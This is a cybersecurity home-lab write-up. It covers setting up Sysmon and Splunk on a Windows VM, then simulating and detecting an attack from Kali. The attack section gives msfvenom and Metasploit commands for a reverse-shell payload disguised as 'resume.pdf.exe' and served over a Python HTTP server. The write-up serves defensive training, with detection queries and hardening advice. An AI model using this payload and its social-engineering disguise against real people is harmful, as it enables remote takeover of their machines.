# Cybersecurity Home Lab: A Virtual Environment for Practical Skill Development

---

## Core Configuration

1.  **Virtual Machines:**
    * Windows 10 (Target): 192.168.20.10 | 4GB RAM | 40GB HDD
    * Kali Linux (Attacker): 192.168.20.11 | 4GB RAM | 40GB HDD

2.  **Sysmon Installation & Configuration:**
    * Downloaded Sysmon to: `C:\Program Files\Microsoft\Sysmon\`
    * Installed with config: `"C:\Program Files\Microsoft\Sysmon\Sysmon.exe" -i sysmon-config.xml`
    * **Sysmon Configuration Rules:** The `sysmon-config.xml` was configured to log **Process Creation** (Event ID 1) and **Network Connections** (Event ID 3), which are key indicators of compromise.
    * Verified installation: `sc query Sysmon`
    * Confirmed logs in Event Viewer: Applications and Services Logs > Microsoft > Windows > Sysmon > Operational

3.  **Splunk Integration:**
    * Restarted Splunk service to recognize new Sysmon logs.
    * Performed in Splunk Web:
        * Settings > Indexes > Created `endpoint` index.
        * Configured inputs for:
            * Windows Event Logs (Security/System/Application)
            * Sysmon Operational logs
    * Verification:
        * Search & Reporting app
        * Query: `index=endpoint`
        * Result: Successfully received 69 events.

---

## Attack Simulation

1.  **Network Reconnaissance (Kali):**
    * `nmap -sV -sC 192.168.20.10`

2.  **Payload Generation:**
    * `msfvenom -p windows/meterpreter/reverse_tcp LHOST=192.168.20.11 LPORT=4444 -f exe > resume.pdf.exe`
    * **Note:** The `.pdf` extension was used to socially engineer the target into executing the file.

3.  **Malware Delivery:**
    * On Kali, a simple Python 3 HTTP server was started: `python3 -m http.server 8080`
    * The malware `resume.pdf.exe` was downloaded on the Windows VM via a web browser from `http://192.168.20.11:8080`.

4.  **Metasploit Handler:**
    * `use exploit/multi/handler`
    * `set payload windows/meterpreter/reverse_tcp`
    * `set LHOST 192.168.20.11`
    * `set LPORT 4444`
    * `exploit`
    * _Execution:_ The `resume.pdf.exe` was executed on the Windows VM, establishing a Meterpreter session with the Metasploit handler.

---

## Defensive Monitoring

1.  **Real-time Detection:**
    * Monitored Splunk for indicators of compromise (IOCs) as they occurred:
        * New process creation events: `index=endpoint EventCode=1 Image="*\\resume.pdf.exe"`
        * Network connections: `index=endpoint EventCode=3 destinationIP="192.168.20.11"`
        * Correlation: `index=endpoint EventCode=3 Image="*\\resume.pdf.exe"`

2.  **Post-Execution Analysis:**
    * Reviewed all 69 indexed events to understand the attack timeline.
    * Identified malicious activity patterns, specifically the **parent-child relationship** of the malicious process and its outbound connection. The following Splunk query was used to confirm this:
    * `index=endpoint EventCode=1 Image="*\\resume.pdf.exe" | table _time, host, User, Image, ParentImage`
    * This query confirmed that `resume.pdf.exe` was spawned by `ParentImage="*\\explorer.exe"`, indicating it was a user-executed file.
    * Based on this analysis, alerts were created for similar future events to automate detection.

3.  **Defensive Recommendations:**
    * **Application Control:** Implementing **Windows AppLocker** or similar policies to prevent unauthorized executables from running.
    * **Firewall Rules:** Configuring firewall rules to block outbound connections on non-standard ports like `4444`.
    * **User Awareness:** Educating users on the dangers of social engineering and the importance of recognizing suspicious file names with double extensions.

---

## Conclusion

Successfully demonstrated:
✓ Endpoint monitoring with Sysmon.
✓ Centralized logging with Splunk.
✓ Attack detection capabilities.
✓ A safe environment for security testing.
